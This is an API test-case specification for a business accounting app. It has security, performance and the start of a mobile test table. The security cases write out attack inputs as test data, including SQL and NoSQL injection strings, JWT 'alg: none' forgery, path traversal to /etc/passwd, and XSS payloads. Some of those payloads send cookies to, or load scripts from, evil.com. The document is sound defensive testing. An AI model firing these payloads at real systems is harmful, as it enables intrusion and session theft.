| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|-------|--------|-------------|--------------|-------------|-----------------|
| TC-SEC-001 | Security | SQL injection in search param returns sanitized results | No SQL DB but test param handling | 1. GET /api/users?search=";DROP TABLE users;-- with JWT | 200, treated as literal string, no error, no data loss |
| TC-SEC-002 | Security | SQL injection in ordering param | None | 1. GET /api/users?ordering=";SELECT * FROM users;-- with JWT | 200, ordering treated as literal string, defaults to no sort or safe fallback |
| TC-SEC-003 | Security | SQL injection in party name during creation | None | 1. POST /api/parties `{"name":"';DELETE FROM parties;--","type":"customer"}` with JWT | 200, name stored as literal string (escaped/sanitized) |
| TC-SEC-004 | Security | SQL injection via date filter | None | 1. GET /api/sales?from="2026-01-01' OR '1'='1" with JWT | 200, treated as invalid date, returns 400 or ignores |
| TC-SEC-005 | Security | XSS in party name — stored and reflected | None | 1. POST /api/parties `{"name":"<script>alert('xss')</script>","type":"customer"}` with JWT | 200, name stored as literal HTML (encoded), GET returns escaped string |
| TC-SEC-006 | Security | XSS in product description field | None | 1. POST /api/products `{"name":"Test","sku":"XSS-001","rate":10,"description":"<img onerror='fetch(\"https://evil.com/steal\")'>"}` with JWT | 200, stored description is HTML-encoded, no script execution |
| TC-SEC-007 | Security | XSS in sale invoice note field | Sale exists | 1. PATCH /api/sales/<id> `{"notes":"<script>document.location='https://evil.com/?c='+document.cookie</script>"}` with JWT | 200, notes stored safely, output is HTML-escaped |
| TC-SEC-008 | Security | XSS in customer email field | None | 1. POST /api/customers `{"name":"Test","email":"<script>alert(1)</script>@x.com"}` with JWT | 400, invalid email format rejected (validates email before storing) |
| TC-SEC-009 | Security | XSS search query reflected in response | None | 1. GET /api/parties?search="<b>bold</b>" with JWT | 200, search term reflected as escaped text `<b>bold</b>`, not rendered HTML |
| TC-SEC-010 | Security | CSRF protection — POST without X-Requested-With header | None | 1. POST /api/users (non-api_entry) without `X-Requested-With` header | 403, `{"detail":"CSRF Failed: CSRF token missing or incorrect"}` |
| TC-SEC-011 | Security | CSRF protection — PATCH without X-Requested-With | None | 1. PATCH /api/settings `{"currency":"EUR"}` without X-Requested-With | 403, CSRF error |
| TC-SEC-012 | Security | CSRF protection — DELETE without X-Requested-With | None | 1. DELETE /api/products/<id> without X-Requested-With header | 403, CSRF error |
| TC-SEC-013 | Security | CSRF protection — X-Requested-With: XMLHttpRequest passes | None | 1. POST /api/sales with `X-Requested-With: XMLHttpRequest` header and JWT | 200 (CSRF accepted) |
| TC-SEC-014 | Security | api_entry is CSRF exempt | None | 1. POST /api/auth/login without X-Requested-With header | 200 (api_entry is exempt) |
| TC-SEC-015 | Security | JWT token tampering — invalid signature returns 401 | Valid JWT structure | 1. Modify last segment of JWT (signature) 2. GET /api/users with tampered JWT | 401, `{"detail":"Token is invalid"}` |
| TC-SEC-016 | Security | JWT token tampering — altered payload returns 401 | Valid JWT | 1. Decode JWT, modify `sub` from "admin" to "superadmin", re-encode with wrong key 2. Send request | 401, `{"detail":"Token is invalid"}` |
| TC-SEC-017 | Security | JWT token tampering — alg: none attack | None | 1. Craft JWT with `{"alg":"none"}` in header, arbitrary payload, empty signature 2. Send request | 401, `{"detail":"Token is invalid"}` |
| TC-SEC-018 | Security | JWT token tampering — alg: HS256 with public key | None | 1. Craft JWT with HS256 algorithm but use known public key to sign 2. Send request | 401, `{"detail":"Token is invalid"}` |
| TC-SEC-019 | Security | Expired JWT returns 401 | JWT with past expiry | 1. Set system clock ahead or use pre-generated expired token 2. GET /api/users | 401, `{"detail":"Token is expired"}` |
| TC-SEC-020 | Security | Expired JWT on mobile endpoint returns 401 | Expired JWT, pf-mobile-api enabled | 1. GET /api/mobile/bootstrap with expired JWT | 401, `{"detail":"Token is expired"}` |
| TC-SEC-021 | Security | JWT missing sub claim returns 401 | JWT without sub | 1. Craft JWT with all valid claims except `sub` 2. GET /api/users | 401, `{"detail":"Token is invalid"}` |
| TC-SEC-022 | Security | JWT missing exp claim returns 401 | JWT without exp | 1. Craft JWT valid but no `exp` field 2. GET /api/users | 401, `{"detail":"Token is invalid"}` |
| TC-SEC-023 | Security | Revoked token (after logout) returns 401 | Token in blocklist | 1. Login, get JWT 2. POST /api/auth/logout 3. GET /api/users with same JWT | 401, `{"detail":"Token has been revoked"}` |
| TC-SEC-024 | Security | Revoked refresh token cannot obtain new tokens | RT revoked | 1. Login, get RT 2. Logout (revokes RT) 3. POST /api/auth/refresh with revoked RT | 401, `{"error":"Refresh token revoked"}` |
| TC-SEC-025 | Security | Session revocation across devices | Two active sessions | 1. Login on two devices 2. POST /api/auth/logout on device 1 3. Use device 1 JWT | Device 1: 401; Device 2: still 200 (session-isolated) |
| TC-SEC-026 | Security | Brute force — 10 failed logins triggers rate limit | None | 1. POST /api/auth/login 10 times with wrong password 2. 11th attempt | 429, `{"error":"Too many authentication attempts"}` |
| TC-SEC-027 | Security | Brute force — correct credentials still blocked after limit | 10 failed attempts | 1. 10 failed logins from IP A 2. Attempt with correct credentials from IP A | 429 (rate-limited regardless of valid password) |
| TC-SEC-028 | Security | Brute force counter resets after 5 minutes | Rate limited | 1. Trigger rate limit 2. Wait 5 minutes 3. Login with correct credentials | 200 |
| TC-SEC-029 | Security | Password < 8 chars returns 400 | None | 1. POST /api/users `{"username":"user1","email":"u@t.com","password":"Ab1!"}` with admin JWT | 400, `{"error":"Password must be at least 8 characters"}` |
| TC-SEC-030 | Security | Password without uppercase returns 400 | None | 1. POST /api/users `{"username":"user1","email":"u@t.com","password":"abcdef1!@"}` | 400, `{"error":"Password must contain an uppercase letter"}` |
| TC-SEC-031 | Security | Password without digit returns 400 | None | 1. POST /api/users `{"username":"user1","email":"u@t.com","password":"Abcdefg!@"}` | 400, `{"error":"Password must contain a digit"}` |
| TC-SEC-032 | Security | Password without special char returns 400 | None | 1. POST /api/users `{"username":"user1","email":"u@t.com","password":"Abcdefg1"}` | 400, `{"error":"Password must contain a special character"}` |
| TC-SEC-033 | Security | Strong password accepted: Abcdef1!@# | None | 1. POST /api/users `{"username":"user1","email":"u@t.com","password":"Abcdef1!@#"}` with admin JWT | 200, user created |
| TC-SEC-034 | Security | Duplicate email registration returns 400 | Email exists | 1. POST /api/users `{"username":"userA","email":"existing@test.com","password":"Str0ng!Pass"}` with admin JWT | 400, `{"error":"Email already exists"}` |
| TC-SEC-035 | Security | Duplicate email case-insensitive check | Email "Admin@Test.com" exists | 1. POST /api/users `{"username":"userB","email":"admin@test.com","password":"Str0ng!Pass"}` with admin JWT | 400, `{"error":"Email already exists"}` (case-insensitive) |
| TC-SEC-036 | Security | Email normalization — email with + alias treated as distinct (or blocked) | None | 1. POST /api/users `{"username":"userC","email":"user+tag@test.com","password":"Str0ng!Pass"}` with admin JWT | 200, or 400 if + aliases blocked per policy |
| TC-SEC-037 | Security | Email with trailing dots normalized | None | 1. POST /api/users `{"username":"userD","email":"user.@test.com","password":"Str0ng!Pass"}` | 400 (invalid email due to trailing dot) or normalized |
| TC-SEC-038 | Security | Rate limit by IP — different IPs unaffected | None | 1. Fail login from IP A 10 times 2. Login from IP B | IP B succeeds (200) |
| TC-SEC-039 | Security | Rate limit by IP — same IP across different endpoints | IP A | 1. Fire 120 GET /api/health and GET /api/users from IP A 2. 121st request | 429 (general rate limit is per IP) |
| TC-SEC-040 | Security | Rate limit by user — authenticated user hitting multiple endpoints | User JWT | 1. Fire 120 requests across various endpoints with same JWT 2. 121st request | 429 (rate limit by user ID in JWT) |
| TC-SEC-041 | Security | Rate limit headers present in response | None | 1. Send any API request | Response includes `X-RateLimit-Limit`, `X-RateLimit-Remaining`, `X-RateLimit-Reset` |
| TC-SEC-042 | Security | CORS — allowed origin reflected in response | None | 1. GET /api/health with Origin: https://app.RhinoKhata.com | 200, `Access-Control-Allow-Origin: https://app.RhinoKhata.com` |
| TC-SEC-043 | Security | CORS — disallowed origin blocked | None | 1. GET /api/health with Origin: https://malicious.com | 200, but `Access-Control-Allow-Origin` not matching malicious.com (or absent) |
| TC-SEC-044 | Security | CORS — null origin handled safely | None | 1. GET /api/health with Origin: null | 200, handled without error |
| TC-SEC-045 | Security | CORS credentials header not set (API is public-origin-safe) | None | 1. OPTIONS /api/users with Origin: https://app.RhinoKhata.com | `Access-Control-Allow-Credentials` not set to `true` |
| TC-SEC-046 | Security | HTTP method override via X-HTTP-Method-Override blocked | None | 1. POST /api/sales with `X-HTTP-Method-Override: DELETE` | 405 or ignored; actual DELETE is not performed |
| TC-SEC-047 | Security | HTTP method override via _method param blocked | None | 1. POST /api/users?_method=DELETE | 405 or ignored |
| TC-SEC-048 | Security | Path traversal in file upload filename | None | 1. POST /api/upload/document with filename "../../etc/passwd.pdf" as multipart | 400, `{"error":"Invalid filename"}` |
| TC-SEC-049 | Security | Path traversal in file upload — absolute path | None | 1. POST /api/upload/document with filename "C:\\Windows\\system32\\evil.exe" | 400, `{"error":"Invalid filename"}` |
| TC-SEC-050 | Security | JSON injection — extra fields in payload ignored | None | 1. POST /api/parties `{"name":"Test","type":"customer","$where":"1=1","__proto__":{"admin":true}}` with JWT | 200, extra fields ignored/sanitized, prototype not polluted |
| TC-SEC-051 | Security | JSON injection — MongoDB operator in payload | None | 1. POST /api/users `{"username":"hacker","email":"h@x.com","password":"Str0ng!","$set":{"role":"admin"}}` with admin JWT | 200, `$set` ignored, role remains default |
| TC-SEC-052 | Security | JSON injection — $gt operator in login | None | 1. POST /api/auth/login `{"username":{"$gt":""},"password":"guess"}` | 401 (operator treated as literal string or rejected) |
| TC-SEC-053 | Security | JSON injection — $ne operator bypass attempt | None | 1. POST /api/auth/login `{"username":{"$ne":""},"password":{"$ne":""}}` | 401, authentication not bypassed |
| TC-SEC-054 | Security | NoSQL injection — $where in query param | None | 1. GET /api/users?search[$where]="1==1" with JWT | 400 or treated as literal, no data leak |
| TC-SEC-055 | Security | NoSQL injection — $regex in search | None | 1. GET /api/users?search[$regex]=".*" with JWT | 400 or treated literal, no unauthorized data access |
| TC-SEC-056 | Security | NoSQL injection — $in operator in ID param | None | 1. GET /api/users/{\\"$in\\":["admin","superadmin"]} with JWT | 404 (invalid ObjectId format) |
| TC-SEC-057 | Security | Permission escalation — limited user accessing admin routes | Regular user JWT | 1. GET /api/admin/users with regular JWT | 403, `{"error":"Insufficient permissions"}` |
| TC-SEC-058 | Security | Permission escalation — limited user deleting users | Regular user JWT | 1. DELETE /api/users/<any_id> with regular user JWT | 403, `{"error":"Insufficient permissions"}` |
| TC-SEC-059 | Security | Permission escalation — limited user creating admin user | Regular user JWT | 1. POST /api/users `{"username":"hacker","password":"Str0ng!","role":"admin"}` with regular JWT | 403 or 200 with role forced to default (viewer) |
| TC-SEC-060 | Security | Workspace isolation — User A cannot access User B's data | Two workspaces exist | 1. User A JWT accesses GET /api/sales/<sale_owned_by_user_B> | 404 (not found for User A's workspace) |
| TC-SEC-061 | Security | Workspace isolation — User A search returns only A's data | Two workspaces, each with data | 1. User A searches GET /api/parties?search=test | 200, results contain only User A's parties, no cross-contamination |
| TC-SEC-062 | Security | Workspace isolation — User A modifies User B's product URL | Valid JWT A | 1. PATCH /api/products/<product_owned_by_B> with User A's JWT | 404 (product not in User A's scope) |
| TC-SEC-063 | Security | Workspace isolation — API returns empty list for other workspace | Two workspaces, each with data | 1. User A lists GET /api/users | 200, only User A's workspace users returned |
| TC-SEC-064 | Security | Role bypass — viewer role cannot create records | Viewer JWT | 1. POST /api/sales with viewer role JWT | 403, `{"error":"Insufficient permissions"}` |
| TC-SEC-065 | Security | Role bypass — viewer role cannot delete records | Viewer JWT | 1. DELETE /api/parties/<id> with viewer role JWT | 403, `{"error":"Insufficient permissions"}` |
| TC-SEC-066 | Security | Role bypass — viewer role cannot update records | Viewer JWT | 1. PATCH /api/products/<id> with viewer role JWT | 403, `{"error":"Insufficient permissions"}` |
| TC-SEC-067 | Security | Role bypass — accountant cannot access admin panel | Accountant JWT | 1. GET /api/admin/users with accountant JWT | 403, `{"error":"Insufficient permissions"}` |
| TC-SEC-068 | Security | Role bypass — admin cannot manage platform settings | Admin JWT (not PA) | 1. POST /api/admin/platform/settings with admin JWT | 403 (only Platform Admin can) |
| TC-SEC-069 | Security | Script injection in invoice fields — sale notes | None | 1. POST /api/sales `{"party":"<id>","items":[],"notes":"<script src='https://evil.com/hook.js'></script>"}` with JWT | 200, notes sanitized, script tag stored as text |
| TC-SEC-070 | Security | Script injection in party address field | None | 1. POST /api/parties `{"name":"Test","address":"<iframe src='https://evil.com'></iframe>","type":"customer"}` with JWT | 200, address HTML-escaped |
| TC-SEC-071 | Security | Script injection in product SKU field | None | 1. POST /api/products `{"name":"Test","sku":"<img src=x onerror='alert(1)'>","rate":10}` with JWT | 200, SKU sanitized (alphanumeric validation likely rejects) or escaped |
| TC-SEC-072 | Security | Session fixation — login should issue new token always | None | 1. POST /api/auth/login with credentials | 200, new `access_token` and `refresh_token` returned each time |
| TC-SEC-073 | Security | Multiple logins — older JWT remains valid until expiry | User logs in twice | 1. Login (get JWT1) 2. Login again (get JWT2) 3. Use JWT1 | 200 (JWT1 still valid, no rotation on re-login) |
| TC-SEC-074 | Security | Token with excessively long payload rejected | None | 1. Create JWT with 10KB payload 2. Send in Authorization header | 401, `{"detail":"Token is invalid"}` (payload size check) |
| TC-SEC-075 | Security | Unusual HTTP headers injection via payload | None | 1. POST /api/parties `{"name":"Test\nContent-Length: 0","type":"customer"}` with JWT | 200, newline characters stripped from name |
| TC-SEC-076 | Security | Zero-length password rejected | None | 1. POST /api/users `{"username":"test","email":"t@t.com","password":""}` with admin JWT | 400, `{"error":"Password cannot be empty"}` |
| TC-SEC-077 | Security | Whitespace-only password rejected | None | 1. POST /api/users `{"username":"test","email":"t@t.com","password":"        "}` with admin JWT | 400, `{"error":"Password must be at least 8 characters"}` |
| TC-SEC-078 | Security | Unicode in password accepted | None | 1. POST /api/users `{"username":"test","email":"t@t.com","password":"Pässw0rd!⭐"}` with admin JWT | 200, user created (unicode passwords allowed) |
| TC-SEC-079 | Security | Content-Type manipulation — text/plain rejected | None | 1. POST /api/users with `Content-Type: text/plain` and raw text body | 415 or 400, `{"error":"Unsupported media type"}` |
| TC-SEC-080 | Security | Content-Type — application/xml rejected | None | 1. POST /api/sales with `Content-Type: application/xml` and XML body | 415 or 400, `{"error":"Unsupported media type"}` |
| TC-SEC-081 | Security | Accept header validation | None | 1. GET /api/health with `Accept: text/html` | 200, JSON returned (API always returns JSON) |
| TC-SEC-082 | Security | HTTP Host header injection | None | 1. GET /api/health with `Host: evil.com` | 200, but `Host` not used in response (safe) |
| TC-SEC-083 | Security | Referer header leakage prevention | None | 1. GET /api/mobile/bootstrap with Referer header | 200, no sensitive data leaked in redirect or referrer |
| TC-SEC-084 | Security | Secure cookie flags for session cookies (if used) | None | 1. Inspect response cookies from POST /api/auth/login | If Set-Cookie present, flags include `HttpOnly`, `Secure`, `SameSite=Lax` |
| TC-SEC-085 | Security | API returns minimal error info in production | Production mode | 1. POST /api/auth/login with wrong password | 401, `{"error":"Invalid credentials"}` — no hint whether username or password was wrong |
| TC-SEC-086 | Security | Stack traces not exposed in production | Production mode | 1. Trigger internal error (e.g., malformed payload) | Response error does NOT contain traceback, file paths, or line numbers |
| TC-SEC-087 | Security | Rate limit applies to all endpoints equally | None | 1. Rapidly call /api/health, /api/users, /api/products 120 times combined | 121st call returns 429 |
| TC-SEC-088 | Security | Auth routes have stricter rate limit (10/5min) | None | 1. POST /api/auth/login 10 times from same IP | 11th attempt returns 429 with shorter window |
| TC-SEC-089 | Security | Authenticated user rate limit independent of IP | Same user, different IPs | 1. User A hits 120 requests from IP 1 and IP 2 combined | 121st request returns 429 (per-user counter) |
| TC-SEC-090 | Security | Platform admin token has unrestricted rate limit | PA token | 1. PA token fires 200 rapid requests | All 200 (PA tokens may have higher or no rate limit) |
| TC-SEC-091 | Security | X-Forwarded-For header for IP rate limiting behind proxy | Behind proxy | 1. Send request with `X-Forwarded-For: 1.2.3.4` | Rate limit applied to 1.2.3.4, not proxy IP |
| TC-SEC-092 | Security | X-Real-IP header respected when X-Forwarded-For absent | Behind proxy | 1. Send request with `X-Real-IP: 5.6.7.8` | Rate limit applied to 5.6.7.8 |
| TC-SEC-093 | Security | IDOR — User A modifies their own resource (should succeed) | User A owns resource | 1. PATCH /api/parties/<party_owned_by_A> with User A JWT | 200, update succeeds |
| TC-SEC-094 | Security | IDOR — User A reads User B's resource (sale) by ObjectId | Two workspaces | 1. User A GET /api/sales/<User_B_sale_id> | 404 (not in User A's workspace scope) |
| TC-SEC-095 | Security | ObjectId format validation — invalid ObjectId returns 400 | None | 1. GET /api/users/not-an-object-id with JWT | 400, `{"error":"Invalid ID format"}` |
| TC-SEC-096 | Security | ObjectId injection — 24-char hex but non-existent returns 404 | None | 1. GET /api/sales/aaaaaaaaaaaaaaaaaaaaaaaa with JWT | 404, `{"error":"Sale not found"}` |
| TC-SEC-097 | Security | Billing expired returns 402 on write endpoints | Workspace expired, pf-billing-automation | 1. POST /api/sales with JWT from expired workspace | 402, `{"error":"Payment required. Workspace access suspended"}` |
| TC-SEC-098 | Security | Billing expired returns 402 on bootstrap | Workspace suspended | 1. GET /api/bootstrap with JWT from suspended workspace | 402, `{"error":"Payment required"}` |
| TC-SEC-099 | Security | Billing expired returns 402 on report generation | Workspace expired | 1. POST /api/reports/sales with JWT from expired workspace | 402, `{"error":"Payment required"}` |
| TC-SEC-100 | Security | Billing payment required — read endpoints may still work (or not) | Workspace expired | 1. GET /api/parties with JWT from expired workspace | 402 or 200 (per policy — configurable) |

---

## Performance (50 Test Cases)

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|-------|--------|-------------|--------------|-------------|-----------------|
| TC-PERF-001 | Performance | Health endpoint response time | None | 1. Send GET /api/health 2. Measure response time | Response time < 50ms |
| TC-PERF-002 | Performance | Health/ready endpoint response time | MongoDB running | 1. Send GET /api/health/ready 2. Measure response time | Response time < 100ms |
| TC-PERF-003 | Performance | Login response time | User exists | 1. POST /api/auth/login with valid credentials 2. Measure time | Response time < 200ms |
| TC-PERF-004 | Performance | Bootstrap load time | User has active workspace with data | 1. GET /api/bootstrap with JWT 2. Measure response time | Response time < 500ms |
| TC-PERF-005 | Performance | Create product response time | None | 1. POST /api/products `{"name":"PerfTest","sku":"PERF-001","rate":100}` with JWT 2. Measure time | Response time < 200ms |
| TC-PERF-006 | Performance | List sales (100 records) | 100 sales exist | 1. GET /api/sales?pageSize=100 with JWT 2. Measure time | Response time < 300ms |
| TC-PERF-007 | Performance | Journal entry creation with 10 lines | Valid accounts exist | 1. POST /api/journal with 10-line balanced entry 2. Measure time | Response time < 500ms |
| TC-PERF-008 | Performance | Report generation (sales report) | 1000 sales exist in range | 1. POST /api/reports/sales `{"from":"2025-01-01","to":"2026-06-30","groupBy":"month"}` with JWT 2. Measure time | Response time < 2000ms |
| TC-PERF-009 | Performance | Metrics endpoint response time | At least 100 requests served | 1. Generate 100 requests 2. GET /api/metrics 3. Measure time | Response time < 100ms |
| TC-PERF-010 | Performance | Schema audit response time | 10+ collections with documents | 1. GET /api/schema/audit with admin JWT 2. Measure time | Response time < 3000ms |
| TC-PERF-011 | Performance | Concurrent login — 10 users | 10 user credentials exist | 1. Fire 10 simultaneous POST /api/auth/login | All return 200, all response times < 500ms |
| TC-PERF-012 | Performance | Concurrent create sales — 5 users | 5 users with permissions, parties, products | 1. 5 users simultaneously create sales via POST /api/sales | All 200, all response times < 1000ms |
| TC-PERF-013 | Performance | Concurrent report generation — 3 users | 3 users requesting different reports | 1. 3 users simultaneously POST /api/reports/sales, /api/reports/purchase, /api/reports/stock | All 200, all response times < 3000ms |
| TC-PERF-014 | Performance | Pagination performance — page 100 of 1000 records | 1000 users exist | 1. GET /api/users?page=100&pageSize=10 with JWT 2. Measure time | Response time < 200ms (deep pagination) |
| TC-PERF-015 | Performance | Search performance — filter 1000 products | 1000 products exist | 1. GET /api/products?search=test with JWT 2. Measure time | Response time < 300ms (efficient text search) |
| TC-PERF-016 | Performance | Search with no matches | 1000 products exist | 1. GET /api/products?search=zzzznonexistent with JWT 2. Measure time | Response time < 200ms (fast negative search) |
| TC-PERF-017 | Performance | Large payload creation — 50 sale items | Party and products exist | 1. POST /api/sales with 50 line items 2. Measure time | Response time < 1000ms |
| TC-PERF-018 | Performance | Inventory movement batch — 100 movements | Product exists | 1. POST /api/inventory/bulk with 100 stock-in movements 2. Measure time | Response time < 2000ms |
| TC-PERF-019 | Performance | Trial balance with 500+ accounts | 500 accounts with transactions | 1. GET /api/trial-balance with JWT 2. Measure time | Response time < 1500ms |
| TC-PERF-020 | Performance | Rendering 10K record list | 10000 parties exist | 1. GET /api/parties?pageSize=100 with JWT 2. Measure time | Response time < 1000ms |
| TC-PERF-021 | Performance | Memory usage — single product creation | None | 1. POST /api/products with JWT 2. Check server memory delta | Memory increase < 256MB per request |
| TC-PERF-022 | Performance | Memory usage — large sale creation | Party and products | 1. POST /api/sales with 50 items 2. Check memory | Memory increase < 256MB |
| TC-PERF-023 | Performance | Memory usage — report generation | 1000 sales | 1. POST /api/reports/sales with wide date range 2. Check memory | Memory increase < 256MB |
| TC-PERF-024 | Performance | CPU usage — concurrent report generation | 3 concurrent report requests | 1. Fire 3 report requests simultaneously 2. Monitor CPU | CPU usage < 50% during peak |
| TC-PERF-025 | Performance | CPU usage — bulk operations | None | 1. POST /api/products/bulk with 100 items 2. Monitor CPU | CPU usage < 50% |
| TC-PERF-026 | Performance | PATCH partial update response time | User exists | 1. PATCH /api/users/<id> `{"email":"fast@test.com"}` with JWT 2. Measure time | Response time < 100ms |
| TC-PERF-027 | Performance | DELETE soft-delete response time | User exists | 1. DELETE /api/users/<id> with admin JWT 2. Measure time | Response time < 150ms |
| TC-PERF-028 | Performance | OPTIONS preflight response time | None | 1. OPTIONS /api/users 2. Measure time | Response time < 50ms (no auth needed) |
| TC-PERF-029 | Performance | Rate limit check overhead | None | 1. Send 1 request 2. Measure rate-limit middleware overhead | Overhead < 5ms per request |
| TC-PERF-030 | Performance | Auth token verification time | Valid JWT | 1. GET /api/users with JWT 2. Measure time from receive to dispatch | JWT verify time < 10ms |
| TC-PERF-031 | Performance | Large payload with 500KB body | None | 1. POST /api/parties with 500KB name field (padded) 2. Measure time | 400 (rejected) or response time < 500ms |
| TC-PERF-032 | Performance | File upload performance — 1MB PDF | None | 1. POST /api/upload/document with 1MB PDF 2. Measure time | Response time < 2000ms |
| TC-PERF-033 | Performance | File upload performance — 5MB PDF (max) | None | 1. POST /api/upload/document with 5MB PDF 2. Measure time | Response time < 5000ms |
| TC-PERF-034 | Performance | Concurrent file uploads — 3 users | 3 valid files | 1. 3 users upload 3MB files simultaneously | All complete within 10s total |
| TC-PERF-035 | Performance | Trial balance with date range filter | 500 accounts, 10000 transactions | 1. GET /api/trial-balance?from=2025-01-01&to=2026-06-30 with JWT 2. Measure time | Response time < 2000ms |
| TC-PERF-036 | Performance | Balance sheet generation | 500 accounts with balances | 1. GET /api/balance-sheet?asOn=2026-06-30 with JWT 2. Measure time | Response time < 2000ms |
| TC-PERF-037 | Performance | Profit and loss statement generation | 1000 transactions in period | 1. GET /api/pl?from=2025-04-01&to=2026-03-31 with JWT 2. Measure time | Response time < 2000ms |
| TC-PERF-038 | Performance | GET single record by ID response time | Record exists | 1. GET /api/products/<id> with JWT 2. Measure time | Response time < 50ms |
| TC-PERF-039 | Performance | GET multiple records with sorting | 1000 parties | 1. GET /api/parties?ordering=-balance with JWT 2. Measure time | Response time < 500ms (sorted query) |
| TC-PERF-040 | Performance | GET with multiple filters combined | 1000 sales | 1. GET /api/sales?from=2026-01-01&to=2026-06-30&status=active&party=<id>&pageSize=50 with JWT 2. Measure time | Response time < 800ms (compound filter) |
| TC-PERF-041 | Performance | Mobile bootstrap performance | pf-mobile-api enabled, data exists | 1. GET /api/mobile/bootstrap with JWT 2. Measure time | Response time < 400ms (compact data) |
| TC-PERF-042 | Performance | Mobile sync push — 100 changes | 100 pending records | 1. POST /api/mobile/sync/push with 100 change records 2. Measure time | Response time < 2000ms |
| TC-PERF-043 | Performance | Mobile sync pull — 500 changes since lastSync | 500 updated records | 1. POST /api/mobile/sync/pull `{"lastSync":"2025-01-01T00:00:00Z","collections":["sales","products","parties"]}` with JWT 2. Measure time | Response time < 3000ms |
| TC-PERF-044 | Performance | Schema audit with 20 collections | 20 MongoDB collections populated | 1. GET /api/schema/audit with admin JWT 2. Measure time | Response time < 5000ms |
| TC-PERF-045 | Performance | Warm cache — repeat requests faster | None | 1. GET /api/parties (first) 2. GET /api/parties (second) 3. Compare times | Second request < 60% of first request time |
| TC-PERF-046 | Performance | Pagination with large pageSize (100) | 5000 records exist | 1. GET /api/users?pageSize=100&page=1 with JWT 2. Measure time | Response time < 500ms |
| TC-PERF-047 | Performance | Bulk create 50 products | None | 1. POST /api/products/bulk with 50 items 2. Measure time | Response time < 3000ms |
| TC-PERF-048 | Performance | Bulk update 50 parties | 50 parties exist | 1. PATCH /api/parties/bulk with 50 updates 2. Measure time | Response time < 3000ms |
| TC-PERF-049 | Performance | Database connection pool — 50 concurrent requests | None | 1. Fire 50 concurrent GET /api/health | All 200, no database connection errors |
| TC-PERF-050 | Performance | 30-minute sustained load — 10 req/sec | None | 1. Run load test: 10 req/s for 30 min | Avg response time < 500ms, error rate < 0.1%, no memory leak |

---

## Mobile & Responsive (100 Test Cases)

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|-------|--------|-------------|--------------|-------------|-----------------|
| TC-MOB-001 | Mobile & Responsive | Mobile bootstrap with pf-mobile-api enabled returns 200 | pf-mobile-api feature flag ON, valid JWT | 1. Enable pf-mobile-api 2. GET /api/mobile/bootstrap with JWT | 200, body contains compact bootstrap with user, products, parties |
| TC-MOB-002 | Mobile & Responsive | Mobile bootstrap with pf-mobile-api disabled returns 403 | pf-mobile-api OFF, valid JWT | 1. Disable pf-mobile-api 2. GET /api/mobile/bootstrap with JWT | 403, `{"error":"Mobile API not available"}` |
| TC-MOB-003 | Mobile & Responsive | Mobile bootstrap without token returns 401 | pf-mobile-api enabled | 1. GET /api/mobile/bootstrap without Authorization header | 401, `{"detail":"Authentication credentials were not provided"}` |
| TC-MOB-004 | Mobile & Responsive | Mobile bootstrap with expired token returns 401 | pf-mobile-api enabled | 1. GET /api/mobile/bootstrap with expired JWT | 401, `{"detail":"Token is expired"}` |
| TC-MOB-005 | Mobile & Responsive | Mobile details endpoint — GET /api/mobile/bootstrap/details | pf-mobile-api enabled, valid JWT | 1. GET /api/mobile/bootstrap/details with JWT | 200, extended details including user profile, workspace stats, recent activity |
| TC-MOB-006 | Mobile & Responsive | Mobile sync push — creates records on server | pf-mobile-api enabled, valid JWT | 1. POST /api/mobile/sync/push `{"changes":[{"collection":"products","operation":"create","data":{"name":"MobProduct","sku":"MOB-001","rate":50}}]}` | 200, `applied: 1`, record exists on server |
| TC-MOB-007 | Mobile & Responsive | Mobile sync push — updates existing record | Existing product synced | 1. POST /api/mobile/sync/push `{"changes":[{"collection":"products","operation":"update","filter":{"_id":"<id>"},"data":{"rate":75}}]}` | 200, `applied: 1`, product rate updated to 75 |
| TC-MOB-008 | Mobile & Responsive | Mobile sync push — deletes record | Existing product synced | 1. POST /api/mobile/sync/push `{"changes":[{"collection":"products","operation":"delete","filter":{"_id":"<id>"}}]}` | 200, `applied: 1`, server record deleted |
| TC-MOB-009 | Mobile & Responsive | Mobile sync pull — retrieves new records | New records exist on server | 1. POST /api/mobile/sync/pull `{"lastSync":"2026-06-01T00:00:00Z","collections":["products","parties"]}` with JWT | 200, `changes` contains records created after lastSync |
| TC-MOB-010 | Mobile & Responsive | Mobile sync pull — returns empty if no changes | No new records since lastSync | 1. POST /api/mobile/sync/pull `{"lastSync":"2099-01-01T00:00:00Z"}` with JWT | 200, `changes: []` |
| TC-MOB-011 | Mobile & Responsive | Mobile offline queue — enqueue pending changes | Network unavailable simulation | 1. Disconnect network 2. Make changes on mobile client 3. Check queue | Changes stored in local queue as `pending` operations |
| TC-MOB-012 | Mobile & Responsive | Mobile offline queue — flush on reconnection | Pending offline changes | 1. Reconnect network 2. Trigger sync push from queue | Queue flushed, `applied: N`, server reflects changes |
| TC-MOB-013 | Mobile & Responsive | Mobile sync conflict resolution — server wins by default | Client and server both modified same record | 1. POST /api/mobile/sync/push with stale `updatedAt` | 200, `conflicts` array with `_id`, `serverVersion` data, `applied: 0` |
| TC-MOB-014 | Mobile & Responsive | Mobile sync conflict — force client resolution | Client sends force flag | 1. POST /api/mobile/sync/push `{"changes":[{"collection":"products","operation":"update","filter":{"_id":"<id>"},"data":{"name":"ClientName"},"force":true}]}` | 200, `applied: 1`, client data overwrites server |
| TC-MOB-015 | Mobile & Responsive | Mobile namespace stripping — /api/mobile/sales dispatches to sales | pf-mobile-api enabled | 1. GET /api/mobile/sales with JWT | 200, same response as /api/sales (api_entry strips /mobile/ prefix) |
| TC-MOB-016 | Mobile & Responsive | Mobile namespace stripping — /api/mobile/parties dispatches to parties | pf-mobile-api enabled | 1. GET /api/mobile/parties with JWT | 200, same response as /api/parties |
| TC-MOB-017 | Mobile & Responsive | Mobile namespace stripping — /api/mobile/products dispatches to products | pf-mobile-api enabled | 1. GET /api/mobile/products with JWT | 200, same response as /api/products |
| TC-MOB-018 | Mobile & Responsive | Mobile namespace stripping — /api/mobile/customers dispatches to customers | pf-mobile-api enabled | 1. GET /api/mobile/customers with JWT | 200, same response as /api/customers |
| TC-MOB-019 | Mobile & Responsive | Mobile CRUD — create product from mobile | pf-mobile-api enabled, valid JWT | 1. POST /api/mobile/products `{"name":"MobProd","sku":"MOB-002","rate":150}` | 200, product created |
